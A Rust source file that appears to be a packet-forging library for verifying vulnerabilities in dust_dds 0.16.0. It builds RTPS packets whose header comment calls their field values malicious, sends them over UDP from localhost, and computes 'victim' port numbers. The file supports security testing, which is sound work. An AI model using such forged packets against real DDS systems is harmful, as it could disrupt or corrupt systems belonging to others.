//! RTPS packet forging library for dust_dds 0.16.0 vulnerability verification.
//! All packets are PROTOCOL-VALID RTPS — only field VALUES are malicious.
//! Wire layouts mirror dust_dds parsers (dds/src/rtps_messages/submessages/*.rs).

use std::io;
use std::net::{SocketAddr, UdpSocket};

pub const DOMAIN: u16 = 88;

// builtin entity ids (dust builtin_constants.rs, standard RTPS)
pub const SPDP_WRITER: [u8; 4] = [0x00, 0x01, 0x00, 0xc2]; // 000100.c2
pub const SPDP_READER: [u8; 4] = [0x00, 0x01, 0x00, 0xc7];
pub const SEDP_PUBS_WRITER: [u8; 4] = [0x00, 0x00, 0x03, 0xc2]; // 000003.c2
pub const SEDP_PUBS_READER: [u8; 4] = [0x00, 0x00, 0x03, 0xc7];
pub const PARTICIPANT_ENTITY: [u8; 4] = [0x00, 0x00, 0x01, 0xc1]; // participant kind

pub const KIND_ACKNACK: u8 = 0x06;
pub const KIND_HEARTBEAT: u8 = 0x07;
pub const KIND_GAP: u8 = 0x08;
pub const KIND_INFO_TS: u8 = 0x09;
pub const KIND_INFO_SRC: u8 = 0x0c;
pub const KIND_INFO_DST: u8 = 0x0e;
pub const KIND_INFO_REPLY: u8 = 0x0f;
pub const KIND_NACK_FRAG: u8 = 0x12;
pub const KIND_DATA: u8 = 0x15;
pub const KIND_DATA_FRAG: u8 = 0x16;

pub fn rtps_header(guid_prefix: [u8; 12]) -> Vec<u8> {
    let mut v = Vec::with_capacity(20);
    v.extend_from_slice(b"RTPS");
    v.extend_from_slice(&[2, 5]);
    v.extend_from_slice(&[0x01, 0x10]); // vendor id (arbitrary)
    v.extend_from_slice(&guid_prefix);
    v
}

/// SequenceNumber wire: high i32 word first, then low u32 word.
pub fn sn_bytes(v: i64) -> [u8; 8] {
    let high = (v >> 32) as i32;
    let low = (v & 0xFFFF_FFFF) as u32;
    let mut b = [0u8; 8];
    b[0..4].copy_from_slice(&high.to_le_bytes());
    b[4..8].copy_from_slice(&low.to_le_bytes());
    b
}

pub fn submsg(kind: u8, flags: u8, content: &[u8]) -> Vec<u8> {
    let mut v = Vec::with_capacity(4 + content.len());
    v.push(kind);
    v.push(flags); // bit0 = 1 -> LittleEndian
    v.extend_from_slice(&(content.len() as u16).to_le_bytes());
    v.extend_from_slice(content);
    v
}

/// HEARTBEAT: readerId, writerId, firstSN, lastSN, count(i32)
pub fn heartbeat(reader: [u8; 4], writer: [u8; 4], first: i64, last: i64, count: i32) -> Vec<u8> {
    let mut c = Vec::with_capacity(28);
    c.extend_from_slice(&reader);
    c.extend_from_slice(&writer);
    c.extend_from_slice(&sn_bytes(first));
    c.extend_from_slice(&sn_bytes(last));
    c.extend_from_slice(&count.to_le_bytes());
    submsg(KIND_HEARTBEAT, 0x01, &c)
}

/// GAP: readerId, writerId, gapStart SN, SequenceNumberSet{base SN, numBits, words}
pub fn gap(reader: [u8; 4], writer: [u8; 4], gap_start: i64, base: i64, num_bits: u32, words: &[u32]) -> Vec<u8> {
    let mut c = Vec::with_capacity(28 + 4 * words.len());
    c.extend_from_slice(&reader);
    c.extend_from_slice(&writer);
    c.extend_from_slice(&sn_bytes(gap_start));
    c.extend_from_slice(&sn_bytes(base));
    c.extend_from_slice(&num_bits.to_le_bytes());
    for w in words {
        c.extend_from_slice(&w.to_le_bytes());
    }
    submsg(KIND_GAP, 0x01, &c)
}

/// NACK_FRAG: readerId, writerId, writerSN, FragmentNumberSet{base u32, numBits, words}, count i32
pub fn nackfrag(reader: [u8; 4], writer: [u8; 4], sn: i64, frag_base: u32, num_bits: u32, words: &[u32]) -> Vec<u8> {
    let mut c = Vec::with_capacity(32 + 4 * words.len());
    c.extend_from_slice(&reader);
    c.extend_from_slice(&writer);
    c.extend_from_slice(&sn_bytes(sn));
    c.extend_from_slice(&frag_base.to_le_bytes());
    c.extend_from_slice(&num_bits.to_le_bytes());
    for w in words {
        c.extend_from_slice(&w.to_le_bytes());
    }
    c.extend_from_slice(&1i32.to_le_bytes());
    submsg(KIND_NACK_FRAG, 0x01, &c)
}

/// DATA with inline QoS option and payload control.
/// flags bits (dust data.rs): [1]=inlineQos(0x02) [2]=data(0x04) [3]=key(0x08)
pub fn data_sub(reader: [u8; 4], writer: [u8; 4], sn: i64, inline_qos: Option<&[u8]>, payload: Option<&[u8]>) -> Vec<u8> {
    let mut c = Vec::new();
    c.extend_from_slice(&0u16.to_le_bytes()); // extraFlags
    c.extend_from_slice(&16u16.to_le_bytes()); // octetsToInlineQos (16+4=20)
    c.extend_from_slice(&reader);
    c.extend_from_slice(&writer);
    c.extend_from_slice(&sn_bytes(sn));
    if let Some(q) = inline_qos {
        c.extend_from_slice(q);
    }
    if let Some(p) = payload {
        c.extend_from_slice(p);
    }
    let mut flags = 0x01u8;
    if inline_qos.is_some() {
        flags |= 0x02;
    }
    if payload.is_some() {
        flags |= 0x04; // data flag
    }
    submsg(KIND_DATA, flags, &c)
}

/// DATAFRAG (dust data_frag.rs): octetsToInlineQos field value = 24 (24+4=28).
pub fn datafrag(reader: [u8; 4], writer: [u8; 4], sn: i64, start: u32, count: u16, fs: u16, data_size: u32, payload: &[u8]) -> Vec<u8> {
    let mut c = Vec::with_capacity(28 + payload.len());
    c.extend_from_slice(&0u16.to_le_bytes());
    c.extend_from_slice(&24u16.to_le_bytes());
    c.extend_from_slice(&reader);
    c.extend_from_slice(&writer);
    c.extend_from_slice(&sn_bytes(sn));
    c.extend_from_slice(&start.to_le_bytes());
    c.extend_from_slice(&count.to_le_bytes());
    c.extend_from_slice(&fs.to_le_bytes());
    c.extend_from_slice(&data_size.to_le_bytes());
    c.extend_from_slice(payload);
    submsg(KIND_DATA_FRAG, 0x01, &c)
}

/// INFO_REPLY: unicast LocatorList (num u32 + 24B each); multicast flag off.
pub fn info_reply_empty() -> Vec<u8> {
    let c = 0u32.to_le_bytes(); // num_locators = 0
    submsg(KIND_INFO_REPLY, 0x01, &c)
}

/// PL_CDR-LE payload: encaps [0,3,0,0] + params(pid u16, len u16, 4-aligned data) + sentinel.
pub fn pl_cdr_params(params: &[(u16, Vec<u8>)]) -> Vec<u8> {
    let mut v = vec![0x00, 0x03, 0x00, 0x00];
    for (pid, data) in params {
        let mut padded = data.clone();
        while padded.len() % 4 != 0 {
            padded.push(0);
        }
        v.extend_from_slice(&pid.to_le_bytes());
        v.extend_from_slice(&(padded.len() as u16).to_le_bytes());
        v.extend_from_slice(&padded);
    }
    v.extend_from_slice(&0x0001u16.to_le_bytes()); // PID_SENTINEL
    v.extend_from_slice(&0u16.to_le_bytes());
    v
}

/// Inline QoS parameter list (no encaps header, sits inside submessage body).
pub fn inline_qos(params: &[(u16, Vec<u8>)]) -> Vec<u8> {
    let mut v = Vec::new();
    for (pid, data) in params {
        let mut padded = data.clone();
        while padded.len() % 4 != 0 {
            padded.push(0);
        }
        v.extend_from_slice(&pid.to_le_bytes());
        v.extend_from_slice(&(padded.len() as u16).to_le_bytes());
        v.extend_from_slice(&padded);
    }
    v.extend_from_slice(&0x0001u16.to_le_bytes());
    v.extend_from_slice(&0u16.to_le_bytes());
    v
}

pub fn assemble(guid_prefix: [u8; 12], submessages: &[Vec<u8>]) -> Vec<u8> {
    let mut v = rtps_header(guid_prefix);
    for s in submessages {
        v.extend_from_slice(s);
    }
    v
}

pub fn send_packet(packet: &[u8], dst: SocketAddr) -> io::Result<usize> {
    let sock = UdpSocket::bind("127.0.0.1:0")?;
    sock.send_to(packet, dst)
}

/// Victim ports, domain 88, participant_id 0 (resolve actual via ss if busy).
pub fn user_unicast() -> u16 {
    7400 + 250 * 88 + 11
}
pub fn meta_unicast() -> u16 {
    7400 + 250 * 88 + 1
}

pub fn make_prefix(seed: u64) -> [u8; 12] {
    let mut p = [0u8; 12];
    p[0] = 0xCC;
    p[1] = 0xDD;
    p[2..10].copy_from_slice(&seed.to_be_bytes());
    p
}
